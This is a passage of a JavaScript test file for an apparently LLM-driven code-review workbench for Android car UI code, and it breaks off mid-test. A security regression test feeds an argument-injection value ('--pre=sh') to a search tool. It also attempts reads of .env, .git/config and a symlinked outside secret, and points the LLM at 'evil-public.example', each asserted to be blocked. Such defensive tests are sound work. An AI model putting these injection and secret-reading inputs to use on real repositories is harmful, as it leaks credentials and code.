    const gerritUnverified = generateGerritSummary(resUnverified.session);
    assert.ok(gerritUnverified.includes('UNVERIFIED_DEVICE - NOT ENDORSED'));
    assert.ok(gerritUnverified.includes('--expect-apk'));

    // 4) Producer UNBOUND (commitSha: null for this repo) MUST report UNBOUND (not STALE_SHA)
    fs.rmSync(unverifiedV2Dir, { recursive: true, force: true });
    const unboundNullShaDir = path.join(mockMcpHome, 'evidence', 'v2-unbound-null-sha');
    fs.mkdirSync(unboundNullShaDir, { recursive: true });
    fs.writeFileSync(
      path.join(unboundNullShaDir, 'evidence.json'),
      JSON.stringify({
        schemaVersion: '2.0',
        status: 'PASS',
        playbookId: 'driving-restriction-ux',
        passedSteps: 7,
        stepCount: 7,
        binding: { repoRoot: repo, commitSha: null, bindingStatus: 'UNBOUND' },
      })
    );
    const resUnboundNull = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resUnboundNull.snapshot.dynamicEvidence?.bindingStatus, 'UNBOUND');

    // 5) Clean HEAD + Evidence v2 FAIL MUST NOT be endorsed in Gerrit summary!
    fs.rmSync(unboundNullShaDir, { recursive: true, force: true });
    const failV2Dir = path.join(mockMcpHome, 'evidence', 'v2-fail');
    fs.mkdirSync(failV2Dir, { recursive: true });
    fs.writeFileSync(
      path.join(failV2Dir, 'evidence.json'),
      JSON.stringify({
        schemaVersion: '2.0',
        status: 'FAIL',
        playbookId: 'multi-display-baseline',
        passedSteps: 3,
        stepCount: 4,
        binding: { repoRoot: repo, commitSha: curSha, workingTreeDirty: false, headChangedDuringRun: false, deviceArtifactMatched: true, bindingStatus: 'VERIFIED_BOUND' },
      })
    );
    const resFail = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resFail.snapshot.dynamicEvidence?.bindingStatus, 'BOUND');
    assert.equal(resFail.snapshot.dynamicEvidence?.status, 'FAIL');
    assert.ok(generateGerritSummary(resFail.session).includes('FAIL - NOT ENDORSED'));

    // 6) Full clean Evidence v2 PASS + APK verified + screenshotManifest sandbox filter + observerEffects + tierBAgent
    fs.rmSync(failV2Dir, { recursive: true, force: true });
    const v2OkDir = path.join(mockMcpHome, 'evidence', 'v2-verified-pass');
    const shotPath = path.join(v2OkDir, 'screenshots', 'disp-0.jpg');
    const outsideShotPath = path.join(mockMcpHome, 'outside-evil.png');
    fs.mkdirSync(path.dirname(shotPath), { recursive: true });
    fs.writeFileSync(shotPath, Buffer.from([0xff, 0xd8, 0xff, 0xd9]));
    fs.writeFileSync(outsideShotPath, Buffer.from([0x89, 0x50, 0x4e, 0x47]));
    fs.writeFileSync(
      path.join(v2OkDir, 'evidence.json'),
      JSON.stringify({
        schemaVersion: '2.0',
        status: 'PASS',
        playbookId: 'driving-restriction-ux',
        passedSteps: 7,
        stepCount: 7,
        binding: { repoRoot: repo, commitSha: curSha, workingTreeDirty: false, headChangedDuringRun: false, deviceArtifactMatched: true, bindingStatus: 'VERIFIED_BOUND' },
        device: { serial: 'emulator-5554', rendererTag: 'EMU_SWIFTSHADER', sysuiArtifact: { apkSha256: 'abcd1234'.repeat(8) } },
        observerEffects: { tierBUsed: true, mirrorDisplays: ['car-mcp-mirror-0'], mirrorRecreateCount: 0 },
        tierBAgent: { version: '2.1.1-tierb', hostJarSha256: '1'.repeat(64), deviceJarSha256: '1'.repeat(64) },
        screenshotManifest: [
          { path: shotPath, bytes: 4, sha256: '0'.repeat(64) },
          { path: outsideShotPath, bytes: 4, sha256: '1'.repeat(64) },
        ],
        steps: [],
      })
    );
    const resV2Ok = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(resV2Ok.snapshot.dynamicEvidence?.bindingStatus, 'BOUND');
    assert.equal(resV2Ok.snapshot.dynamicEvidence?.deviceArtifactVerified, true);
    assert.equal(resV2Ok.snapshot.dynamicEvidence?.screenshots?.length, 1); // outside-evil.png filtered out!
    assert.equal(resV2Ok.snapshot.dynamicEvidence?.observerEffects?.tierBUsed, true);
    const gerritOk = generateGerritSummary(resV2Ok.session);
    assert.ok(gerritOk.includes('[BOUND · APK-VERIFIED]') && gerritOk.includes('EMU_SWIFTSHADER') && gerritOk.includes('Tier-B(observerEffects)'));
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
    process.env.CAR_DEVICE_MCP_HOME = prevMcpHome || '';
  }
});

test('v2 Bugbot Detective Loop + 3x Shuffled Majority Voting + CodeRabbit Falsification Judge', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    const fPath = 'car-sysui/src_override/java/com/android/systemui/car/RearBinderController.kt';
    writeFile(
      repo,
      fPath,
      [
        'package com.android.systemui.car',
        'class RearBinderController {',
        '    fun onSliderMove(v: Int) {',
        '        invokeBinderSync(v)',
        '    }',
        '    private fun invokeBinderSync(v: Int) {}',
        '}',
        '',
      ].join('\n')
    );
    git(['add', '.'], repo);
    git(['commit', '-m', '[Dev] Add RearBinderController'], repo);

    // Custom caller tests Stage 1 Detective tool_call on pass 0 step 0 + 3x Majority Voting
    const m4Id = makeFindingId('L2', { ruleId: 'M4', file: fPath, codeLine: '        invokeBinderSync(v)' });
    const m6Id = makeFindingId('L2', { ruleId: 'M6', file: fPath, codeLine: 'class RearBinderController {' });
    const seenTurnCounts = [];
    const res = await runReviewPipeline(repo, {
      passes: 3,
      customLlmCaller: ({ pass, step, messages }) => {
        if (pass === 0) seenTurnCounts.push(messages.length);
        if (pass === 0 && step === 0) {
          return JSON.stringify({
            tool_call: { name: 'read_file_lines', args: { file: fPath, startLine: 1, endLine: 10 } },
          });
        }
        if (pass === 0) {
          return JSON.stringify({
            findings: [
              { rule_id: 'M4', severity: 'P0_BLOCKER', file: fPath, line: 4, evidence: 'Sync Binder call on UI slider callback.' },
              { rule_id: 'M6', severity: 'P1_QUESTION', file: fPath, line: 2, evidence: 'Missing Dumpable registration.' },
              { rule_id: 'Q4', severity: 'P1_QUESTION', file: fPath, line: 6, evidence: 'Single-pass noisy hallucination.' },
            ],
          });
        }
        if (pass === 1) {
          return JSON.stringify({
            findings: [
              { rule_id: 'M4', severity: 'P0_BLOCKER', file: fPath, line: 4, evidence: 'Main-thread Binder IPC inside onSliderMove.' },
              { rule_id: 'M6', severity: 'P1_QUESTION', file: fPath, line: 2, evidence: 'No Dumpable implementation found.' },
            ],
          });
        }
        return JSON.stringify({
          findings: [
            { rule_id: 'M4', severity: 'P0_BLOCKER', file: fPath, line: 4, evidence: 'High-frequency slider triggers synchronous Binder.' },
          ],
        });
      },
      mockJudgeResponse: JSON.stringify({
        verdicts: [
          { id: m4Id, verdict: 'KEEP', reason: 'Confirmed main-thread sync Binder hazard.' },
          { id: m6Id, verdict: 'REJECT', reason: 'Stateless helper class; Dumpable not required.' },
        ],
      }),
    });

    assert.equal(res.layer2.pipelineStats.passes, 3);
    assert.equal(res.layer2.pipelineStats.detectiveSteps, 1, 'Detective should have executed 1 read-only tool call');
    assert.deepEqual(seenTurnCounts, [1, 3], 'Incremental detective loop must append tool result without replacing turn 0');
    assert.equal(res.layer2.pipelineStats.droppedByVote.length, 1, '1/3 single-pass hallucination must be dropped');
    assert.equal(res.layer2.pipelineStats.judgeRejected.length, 1, 'Judge must reject speculative M6');
    assert.equal(res.layer2.findings.length, 1);
    assert.equal(res.layer2.findings[0].rule_id, 'M4');
    assert.equal(res.layer2.findings[0].votes.count, 3);
    assert.equal(res.layer2.findings[0].judgeVerdict.status, 'NOT_REJECTED');
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('v2 Cross-SHA FIXED_IN_NEW_SHA, Tricorder <10% Circuit Breaker, Isolated Worktree Autofix & Read-Only plan-stack', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    const changeId = 'I1111111111111111111111111111111111111111';
    const fRel = 'car-sysui/src_override/java/com/android/systemui/car/SafeFixController.kt';
    writeFile(
      repo,
      fRel,
      'package com.android.systemui.car\nclass SafeFixController {\n    fun len(s: String?) = s!!.length\n}\n'
    );
    git(['add', '.'], repo);
    git(['commit', '-m', `Introduce Kotlin !! bug\n\nChange-Id: ${changeId}`], repo);
    const sha1 = git(['rev-parse', 'HEAD'], repo);

    // 1. Run check -> M8-BANG fails
    const r1 = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(r1.layer1.passed, false);

    // 2. Verify M8-BANG without verifyCmd -> in-memory L1 check, downgraded to SUGGESTION_ONLY!
    const wtVerify = verifyFixesInIsolatedWorktree(repo, sha1);
    assert.equal(wtVerify.verificationStatus, 'SUGGESTION_ONLY');
    assert.equal(wtVerify.verified, false, 'Uncompiled M8-BANG !! -> ?. must NOT claim verified');
    assert.equal(wtVerify.mode, 'IN_MEMORY_L1');
    assert.equal(wtVerify.afterP0, 0);
    assert.equal(git(['status', '--porcelain'], repo), '', 'Fix verify must NEVER modify user workspace!');
    assert.ok(fs.readFileSync(path.join(repo, fRel), 'utf8').includes('s!!.length'));

    // 3. Refuses auto-apply of SUGGESTION_ONLY unless explicit allowSuggestion
    const refusedApply = applyVerifiedFixesLocally(repo, sha1, { dryRun: false });
    assert.equal(refusedApply.applied, false);

    const applyRes = applyVerifiedFixesLocally(repo, sha1, { dryRun: false, allowSuggestion: true });
    assert.equal(applyRes.applied, true);
    assert.ok(fs.readFileSync(path.join(repo, fRel), 'utf8').includes('s?.length'));

    git(['add', fRel], repo);
    git(['commit', '--amend', '-m', `Fix Kotlin !! using suggested patch\n\nChange-Id: ${changeId}`], repo);

    // 4. Re-check on new Patchset (same Change-Id) -> L1 PASS + FIXED_IN_NEW_SHA!
    const r2 = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(r2.layer1.passed, true);
    assert.equal(r2.session.fixedFromPriorSha.length, 1);
    assert.equal(r2.session.fixedFromPriorSha[0].rule_id, 'M8-BANG');
    assert.equal(r2.session.fixedFromPriorSha[0].state, 'FIXED_IN_NEW_SHA');

    // 5. Tricorder deduplicated telemetry + minSamples >= 20 + repo/profile isolation
    const repoKey = getRepoKey(repo);
    for (let i = 0; i < 3; i++) {
      recordTricorderFeedback({ repoKey, profileName: 'oem-car-sysui', commitSha: sha1, fingerprint: 'M6:same', ruleId: 'M6', category: 'false_positive', reason: 'dup' });
    }
    const govSmall = computeTricorderGovernanceStats({ repoKey, profileName: 'oem-car-sysui' });
    const m6Small = govSmall.rules.find((r) => r.rule_id === 'M6');
    assert.equal(m6Small.disagrees, 1, 'Duplicate disagree must be deduplicated');
    assert.equal(m6Small.status, 'INSUFFICIENT_SAMPLES', 'Samples < 20 must NOT trigger circuit breaker');
    assert.equal(m6Small.notUsefulPct, '—');

    for (let i = 0; i < 20; i++) {
      recordRuleTelemetry('oem-car-sysui', [{ rule_id: 'M6', source: 'LLM_L2', severity: 'P1_QUESTION', fingerprint: `fp-${i}` }], [], { repoKey, commitSha: `sha-${i}` });
      if (i < 4) {
        recordTricorderFeedback({ repoKey, profileName: 'oem-car-sysui', commitSha: `sha-${i}`, fingerprint: `fp-${i}`, ruleId: 'M6', category: 'false_positive', reason: 'noisy' });
      }
    }
    const govFull = computeTricorderGovernanceStats({ repoKey, profileName: 'oem-car-sysui' });
    const m6Full = govFull.rules.find((r) => r.rule_id === 'M6');
    assert.equal(m6Full.status, 'CIRCUIT_BREAKER_ALERT');
    assert.ok(govFull.alertCount >= 1);

    const m8Row = govFull.rules.find((r) => r.rule_id === 'M8-BANG');
    assert.equal(m8Row.status, 'HARD_GATE');
    assert.equal(m8Row.notUsefulPct, 'N/A（L1 不可反驳）');

    // 6. Read-only Gerrit plan-stack with safe escaping & word-boundary matching
    writeFile(repo, 'car-sysui/src_override/res/layout/demo_panel.xml', '<FrameLayout/>\n');
    writeFile(repo, 'car-sysui/src/test/java/com/android/systemui/car/SafeFixControllerTest.kt', 'class SafeFixControllerTest\n');
    const headBefore = git(['rev-parse', 'HEAD'], repo);
    const plan = planGerritStack(repo, { wip: true });
    assert.equal(plan.readOnly, true);
    assert.ok(plan.clCount >= 2);
    assert.ok(plan.stack[0].gitAddCmd.includes("git add -- '"), 'gitAddCmd must use safe single quoting');
    assert.ok(plan.stack[0].pathspecCmd.includes('--pathspec-from-file=-'));
    assert.equal(git(['rev-parse', 'HEAD'], repo), headBefore, 'plan-stack must never touch Git HEAD');

    // 7. Run CarBugBench evaluation suite
    const bench = await runCarBugBench();
    assert.equal(bench.passedCases, bench.totalCases);
    assert.equal(bench.metrics.precision, '100.0%');
    assert.equal(bench.metrics.recall, '100.0%');
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('Security & Data Regressions: rg injection, realpath/sensitive deny, LLM fail-closed 0600, WIP hash, Change-Id, diff parser, XL chunking, median vote & Judge', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  const prevMcpHome = process.env.CAR_DEVICE_MCP_HOME;
  const prevBaseUrl = process.env.CRITIQUE_LLM_BASE_URL;
  const prevAllow = process.env.CRITIQUE_LLM_ALLOWED_HOSTS;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  const mockMcpHome = makeTmpDir('cw-mcp-wip-');
  process.env.CAR_DEVICE_MCP_HOME = mockMcpHome;
  delete process.env.CRITIQUE_LLM_BASE_URL;
  delete process.env.CRITIQUE_LLM_ALLOWED_HOSTS;

  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);

    // 1. rg injection & sensitive file deny-list & glob forbidden
    writeFile(repo, 'local.properties', 'sdk.dir=/secret/path\n');
    writeFile(repo, '.env', 'API_KEY=supersecret\n');
    const outsideSecret = path.join(makeTmpDir('cw-outside-'), 'leak.txt');
    fs.writeFileSync(outsideSecret, 'TOP_SECRET');
    fs.symlinkSync(outsideSecret, path.join(repo, 'evil_link.kt'));

    assert.equal(executeDetectiveTool(repo, 'search_symbol', { symbol: '--pre=sh' }).ok, false);
    assert.equal(executeDetectiveTool(repo, 'search_symbol', { symbol: 'BaseStatusBar', glob: '*.properties' }).ok, false);
    assert.equal(executeDetectiveTool(repo, 'read_file_lines', { file: 'local.properties' }).ok, false);
    assert.equal(executeDetectiveTool(repo, 'read_file_lines', { file: '.env' }).ok, false);
    assert.equal(executeDetectiveTool(repo, 'read_file_lines', { file: '.git/config' }).ok, false);
    assert.equal(executeDetectiveTool(repo, 'read_file_lines', { file: 'evil_link.kt' }).ok, false);

    // 2. LLM fail-closed & llm.json 0600 mode
    const cfgDefault = loadLlmConfig();
    assert.equal(cfgDefault.configured, false, 'LLM must fail-closed without explicit base_url & allowlist');
    assert.equal(cfgDefault.baseUrl, '');
    saveLlmConfig({ provider: 'openai', base_url: 'https://internal-llm.corp/v1', allowed_hosts: ['internal-llm.corp'], api_key: 'sk-test' });
    const stat = fs.statSync(getLlmConfigPath());
    assert.equal(stat.mode & 0o777, 0o600, 'llm.json must be chmod 0600');
    const cfgOk = loadLlmConfig();
    assert.equal(cfgOk.configured, true);
    assert.equal(cfgOk.host, 'internal-llm.corp');

    saveLlmConfig({ provider: 'openai', base_url: 'https://evil-public.example/v1', allowed_hosts: ['internal-llm.corp'], api_key: 'sk-test' });
    assert.equal(loadLlmConfig().configured, false);

    // 3. WIP Session ID content hash changes on edit & untracked file; dynamic evidence stays UNBOUND_WIP
    const w1 = computeCurrentWipSha(repo).wipSha;
    writeFile(repo, 'car-sysui/src_override/java/com/android/systemui/car/NewWip.kt', 'class NewWip\n');
    const w2 = computeCurrentWipSha(repo).wipSha;
    assert.notEqual(w1, w2);
    const headSha = git(['rev-parse', 'HEAD'], repo);
    const evDir = path.join(mockMcpHome, 'evidence', 'head-run');
    fs.mkdirSync(evDir, { recursive: true });
    fs.writeFileSync(path.join(evDir, 'evidence.json'), JSON.stringify({ status: 'PASS', playbookId: 'e2e', binding: { repoRoot: repo, commitSha: headSha } }));
    const wipSnap = buildContextSnapshot(repo, resolveEffectiveProfile(repo), { wip: true });
    assert.equal(wipSnap.dynamicEvidence?.bindingStatus, 'UNBOUND_WIP');

    // 4. parseUnifiedDiff handles content starting with `-- `, `++ b/`, `index `
    const trickyDiff = [
      'diff --git a/foo.kt b/foo.kt',
      'index 1111111..2222222 100644',
      '--- a/foo.kt',
      '+++ b/foo.kt',
      '@@ -1,2 +1,2 @@',
      '--- comment lookalike deleted',
      '+++ b/fake header added',
      ' index lookalike ctx',
      '',
    ].join('\n');
    const parsed = parseUnifiedDiff(trickyDiff);
    assert.equal(parsed.length, 1);
    assert.equal(parsed[0].path, 'foo.kt');
    assert.equal(parsed[0].deletions, 1);
    assert.equal(parsed[0].additions, 1);
    assert.equal(parsed[0].hunks[0].lines[0].text, '-- comment lookalike deleted');
    assert.equal(parsed[0].hunks[0].lines[1].text, '++ b/fake header added');

    // 5. Median severity vote, Judge code context & JUDGE_UNRESPONDED, Promise.allSettled resilience
    const targetFile = 'car-sysui/src_override/java/com/android/systemui/car/NewWip.kt';
    const sampleSnap = {
      repoRoot: repo,
      repoName: 'mock',
      shortSha: 'abc1234',
      files: [{ path: targetFile, ext: '.kt', zone: { id: 'OEM_OVERRIDE', risk: 'high' }, hunks: [{ header: '@@ -0,0 +1,2 @@', lines: [{ type: 'add', newLine: 1, text: 'class NewWip' }, { type: 'add', newLine: 2, text: 'fun go() {}' }] }], addedLines: [{ line: 1, text: 'class NewWip' }] }],
    };
    const voteRes = clusterAndVoteFindings([
      { findings: [{ id: 'L2:M4:f:1', fingerprint: 'fp1', rule_id: 'M4', severity: 'P0_BLOCKER', anchor: { file: targetFile, line: 1 }, evidence: 'one p0' }] },
      { findings: [{ id: 'L2:M4:f:1', fingerprint: 'fp1', rule_id: 'M4', severity: 'NIT', anchor: { file: targetFile, line: 1 }, evidence: 'two nit' }] },
      { findings: [{ id: 'L2:M4:f:1', fingerprint: 'fp1', rule_id: 'M4', severity: 'NIT', anchor: { file: targetFile, line: 1 }, evidence: 'three nit' }] },
    ]);
    assert.equal(voteRes.surviving[0].severity, 'NIT', 'Median severity of [P0, NIT, NIT] must be NIT');

    const jPrompt = buildJudgePrompt(voteRes.surviving, sampleSnap, null, []);
    assert.ok(jPrompt.userPrompt.includes('class NewWip'), 'Judge prompt must include diff code context');
    const jOut = applyJudgeVerdicts(voteRes.surviving, { verdicts: [] });
    assert.equal(jOut.kept[0].judgeVerdict.status, 'JUDGE_UNRESPONDED');

    const settledRes = await runLayer2Critic(
      { ...sampleSnap, stats: { additions: 2, deletions: 0, fileCount: 1 }, clSize: { tier: 'XS' }, commitMessage: 'test' },
      resolveEffectiveProfile(repo),
      { mockPassResponses: ['{bad json', JSON.stringify({ findings: [] }), JSON.stringify({ findings: [] })] }
    );
    assert.equal(settledRes.status, 'COMPLETED');
    assert.equal(settledRes.pipelineStats.failedPasses.length, 1);

    // 6. Chunking splits oversized file sets by budget
    const manyFiles = Array.from({ length: 20 }, (_, i) => ({
      path: `dir/File${i}.kt`,
      zone: { id: 'SOURCE' },
      hunks: [{ header: '@@ -1 +1 @@', lines: [{ type: 'add', newLine: 1, text: 'x'.repeat(200) }] }],
    }));
    const chunks = chunkFilesByBudget(manyFiles, { maxChars: 1000, maxFilesPerChunk: 5 });
    assert.ok(chunks.length >= 4);

    // 7. No cross-CL FIXED_IN_NEW_SHA when Change-Id is absent
    const rNoCid1 = await runReviewPipeline(repo, { wip: false, skipLlm: true, skipTelemetry: true });
    assert.equal(rNoCid1.session.fixedFromPriorSha.length, 0);

    // 8. Verify ui/index.html single-pass highlightCode has zero attribute-mutation regex bug
    const uiHtml = fs.readFileSync(path.join(process.cwd(), 'ui', 'index.html'), 'utf8');
    assert.ok(!uiHtml.includes('tok-str'), 'Old multi-pass tok-str highlighter must be gone');
    assert.ok(uiHtml.includes('Judge 未驳回'));
    assert.ok(!uiHtml.includes('Judge 已验证'));
    assert.ok(!uiHtml.includes('信号纯度 100%'));
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
    process.env.CAR_DEVICE_MCP_HOME = prevMcpHome || '';
    if (prevBaseUrl !== undefined) process.env.CRITIQUE_LLM_BASE_URL = prevBaseUrl;
    if (prevAllow !== undefined) process.env.CRITIQUE_LLM_ALLOWED_HOSTS = prevAllow;
  }
});

test('Kiro N1-N5 regressions: N2 WIP baseline overlap, N3 WIP in-memory fix diff, N4 FIXED proximity, N5 tracked sensitive redaction, 0600 diffs', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  process.env.CRITIQUE_WORKBENCH_HOME = makeTmpDir('cw-home-');
  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);
    const { computeWipBaselineNote } = await import('../src/state.mjs');
    const { buildCriticPrompt } = await import('../src/llm-critic.mjs');
    const { getRepoStateDir } = await import('../src/paths.mjs');

    // N5: Tracked sensitive file (`gradle.properties`) must be redacted from snapshot, diff cache & LLM prompt
    writeFile(repo, 'gradle.properties', 'signingPassword=super_secret_123\n');
    git(['add', 'gradle.properties'], repo);
    git(['commit', '-m', 'Add tracked gradle.properties'], repo);
    writeFile(repo, 'gradle.properties', 'signingPassword=rotated_secret_456\n');
    git(['add', 'gradle.properties'], repo);
    git(['commit', '-m', 'Rotate password'], repo);
    const sensSnap = buildContextSnapshot(repo, resolveEffectiveProfile(repo), { wip: false });
    const gp = sensSnap.files.find((f) => f.path === 'gradle.properties');
    assert.equal(gp.redactedSensitive, true);
    assert.equal(gp.hunks.length, 0);
    const sensPrompt = buildCriticPrompt(sensSnap, resolveEffectiveProfile(repo), []);
    assert.ok(!sensPrompt.userPrompt.includes('rotated_secret_456'), 'Tracked sensitive file contents must never enter LLM prompt');

    // N4: Changing `target!!.length` -> `t!!.length` on same Change-Id must NOT count as FIXED_IN_NEW_SHA!
    const cid = 'I2222222222222222222222222222222222222222';
    const fRel = 'car-sysui/src_override/java/com/android/systemui/car/NearFix.kt';
    writeFile(repo, fRel, 'package com.android.systemui.car\nclass NearFix {\n    fun len(target: String?) = target!!.length\n}\n');
    git(['add', fRel], repo);
    git(['commit', '-m', `PS1\n\nChange-Id: ${cid}`], repo);
    const rPs1 = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(rPs1.layer1.passed, false);

    // P2: diffs/<sha>.json must be 0600
    const diffCachePath = path.join(getRepoStateDir(repo), 'diffs', `${rPs1.session.commitSha}.json`);
    assert.equal(fs.statSync(diffCachePath).mode & 0o777, 0o600, 'diff cache storing source must be chmod 0600');

    // Rename variable only (still has !! on line 3)
    writeFile(repo, fRel, 'package com.android.systemui.car\nclass NearFix {\n    fun len(t: String?) = t!!.length\n}\n');
    git(['add', fRel], repo);
    git(['commit', '--amend', '-m', `PS2 renamed var still !!\n\nChange-Id: ${cid}`], repo);
    const rPs2 = await runReviewPipeline(repo, { skipLlm: true });
    assert.equal(rPs2.session.fixedFromPriorSha.length, 0, 'N4: same-rule nearby !! must NOT be counted as FIXED_IN_NEW_SHA');

    // N2: WIP edits a DIFFERENT file — untouched HEAD P0 in NearFix.kt must NOT be reported as absent/fixed!
    const otherRel = 'car-sysui/src_override/java/com/android/systemui/car/Unrelated.kt';
    writeFile(repo, otherRel, 'package com.android.systemui.car\nclass Unrelated\n');
    const rWipOther = await runReviewPipeline(repo, { wip: true, skipLlm: true });
    const note = computeWipBaselineNote(repo, rWipOther.session);
    assert.equal(note.overlapFileCount, 0);
    assert.equal(note.l1AbsentCount, 0, 'N2: untouched HEAD P0 file must NOT be reported as fixed/absent in WIP');

    // N3: WIP mode fix verification must use `git diff HEAD` (NOT empty HEAD..HEAD) and NOT falsely flag pre-existing !! in another tracked WIP file!
    const otherTracked = 'car-sysui/src_override/java/com/android/systemui/car/OtherTracked.kt';
    writeFile(repo, otherTracked, 'package com.android.systemui.car\nclass OtherTracked {\n    fun old(x: String?) = x!!.length\n}\n');
    git(['add', otherTracked], repo);
    git(['commit', '-m', 'Add OtherTracked with pre-existing !!'], repo);
    // WIP modifies OtherTracked on line 4 (pre-existing line 3 !! is NOT an added line!) AND adds a new !! in NearFix.kt
    writeFile(repo, otherTracked, 'package com.android.systemui.car\nclass OtherTracked {\n    fun old(x: String?) = x!!.length\n    val touched = 1\n}\n');
    writeFile(repo, fRel, 'package com.android.systemui.car\nclass NearFix {\n    fun len(t: String?) = t!!.length\n    fun len2(s: String?) = s!!.length\n}\n');
    const rWipFix = await runReviewPipeline(repo, { wip: true, skipLlm: true });
    assert.equal(rWipFix.layer1.p0Count, 1, 'Only newly added NearFix.kt line 4 !! should be flagged in WIP');
    const vf = verifyFixesInIsolatedWorktree(repo, rWipFix.session.commitSha);
    assert.equal(vf.verificationStatus, 'SUGGESTION_ONLY', `N3 WIP fix verify failed: ${vf.failReason || vf.message}`);
    assert.equal(vf.afterP0, 0, 'Pre-existing !! in OtherTracked.kt must NOT be treated as untracked new P0');
  } finally {
    process.env.CRITIQUE_WORKBENCH_HOME = prevHome || '';
  }
});

test('Set-B L8 enhancements: file-lines sandbox, reviewedFiles, premise, tradeoff Tricorder isolation, trace metadata, peer/self & UI hygiene', async () => {
  const prevHome = process.env.CRITIQUE_WORKBENCH_HOME;
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'critique-l8-b-'));
  process.env.CRITIQUE_WORKBENCH_HOME = home;

  try {
    const repo = initMockOemRepo();
    applyOemSidecar(repo);
    const { getRepoKey } = await import('../src/paths.mjs');
    const {
      recordTricorderFeedback,
      recordRuleTelemetry,
      computeTricorderGovernanceStats,
      runLayer2Critic,
    } = await import('../src/llm-critic.mjs');
    const { resolveFinding } = await import('../src/state.mjs');

    // 1. Create a commit by a DIFFERENT author email to verify peer-CL perspective detection
    const ctrlRel = 'car-sysui/src_override/java/com/android/systemui/car/PeerCtrl.kt';
    writeFile(
      repo,
      ctrlRel,
      [
        'package com.android.systemui.car',
        'class PeerCtrl(private val carPropertyManager: CarPropertyManager) {',
        '    fun onSlider(v: Float) {',
        '        val x = v.coerceIn(0f, 1f)',
        '        carPropertyManager.setFloatProperty(1, 0, x)',
        '    }',
        '}',
      ].join('\n') + '\n'
    );
    git(['add', ctrlRel], repo);
    git(['commit', '--author', 'Peer Engineer <peer.eng@example.com>', '-m', 'Add PeerCtrl'], repo);

    // 2. Verify premise parsing + per-chunk trace (passIdx/chunkLabel/resultSummary)
    const profile = resolveEffectiveProfile(repo);
    const snap = buildContextSnapshot(repo, profile, { wip: false });
    assert.equal(snap.authorEmail, 'peer.eng@example.com');

    let stepCalls = 0;
    const l2 = await runLayer2Critic(snap, profile, {
      passes: 1,
      enableJudge: false,
      customCaller: async ({ step }) => {
        stepCalls++;
        if (step === 0) {
          return JSON.stringify({
            tool_call: { name: 'read_file_lines', args: { file: ctrlRel, startLine: 1, endLine: 7 } },
          });
        }
        return JSON.stringify({
          findings: [
            {
              rule_id: 'M4',
              severity: 'P0_BLOCKER',
              file: ctrlRel,
              line: 5,
              evidence: 'applyBrightness() called synchronously on slider callback.',
              premise: 'onSlider() is invoked on the main UI thread.',
            },
          ],
          six_questions_notes: { Q2: 'checked' },
        });
      },
    });
    assert.ok(stepCalls >= 2);
    assert.equal(l2.findings.length, 1);
    const f = l2.findings[0];
    assert.equal(f.premise, 'onSlider() is invoked on the main UI thread.');
    assert.equal(f.premiseStatus, 'UNVERIFIED');
    assert.equal(f.detectiveTrace.length, 1);
    assert.equal(f.detectiveTrace[0].passIdx, 0);
    assert.equal(f.detectiveTrace[0].chunkLabel, '1/1');
    assert.equal(f.detectiveTrace[0].resultSummary.file, ctrlRel);
    assert.equal(f.detectiveTrace[0].resultSummary.startLine, 1);

    // 3. Verify Tricorder excludes intentional_tradeoff from Not-Useful rate!
    const repoKey = getRepoKey(repo);
    for (let i = 0; i < 20; i++) {
      const sha = `aaaa0000000000000000000000000000000000${String(i).padStart(2, '0')}`;
      const fp = `M6:${ctrlRel}:hash${i}`;
      recordRuleTelemetry(profile.profileName, [{ rule_id: 'M6', source: 'LLM_L2', severity: 'P1_QUESTION', fingerprint: fp }], [], {
        repoKey,
        commitSha: sha,
      });
      if (i < 5) {
        recordTricorderFeedback({
          repoKey,
          profileName: profile.profileName,
          commitSha: sha,
          fingerprint: fp,
          ruleId: 'M6',
          category: 'intentional_tradeoff',
          reason: 'POC architectural tradeoff tracked in ticket',
        });
      }
    }
    const gov = computeTricorderGovernanceStats({ repoKey, profileName: profile.profileName, minSamples: 20 });
    const m6Gov = gov.rules.find((r) => r.rule_id === 'M6');
    assert.ok(m6Gov);
    assert.equal(m6Gov.acceptedTradeoffs, 5, 'intentional_tradeoff must be counted in acceptedTradeoffs');
    assert.equal(m6Gov.disagrees, 0, 'intentional_tradeoff must NOT be counted as false-positive disagree');
    assert.equal(m6Gov.notUsefulRate, 0, 'intentional_tradeoff must NOT inflate Not-Useful rate');
    assert.equal(m6Gov.status, 'HEALTHY', 'intentional_tradeoff must NEVER trip Tricorder 10% circuit breaker');

    // 4. Live HTTP Server checks: /api/state peer perspective, rule.kind, /api/file-lines security, /api/file/reviewed, premise actions
    const srv = await startWorkbenchServer(repo, { port: 0, skipLlm: true, wip: false });
    try {
      const headers = { 'X-Critique-Token': srv.csrfToken };
      const postHeaders = { 'Content-Type': 'application/json', 'X-Critique-Token': srv.csrfToken };

      const stRes = await fetch(`${srv.url}/api/state?mode=head`, { headers });
      assert.equal(stRes.status, 200);
      const stData = await stRes.json();
      assert.equal(stData.reviewPerspective, 'peer', 'Different commit author email must auto-select peer review perspective');
      assert.ok(stData.profile.rules.every((r) => r.kind === 'LLM_RUBRIC' || r.kind === 'L1_DETERMINISTIC'));

      // /api/file-lines valid HEAD read
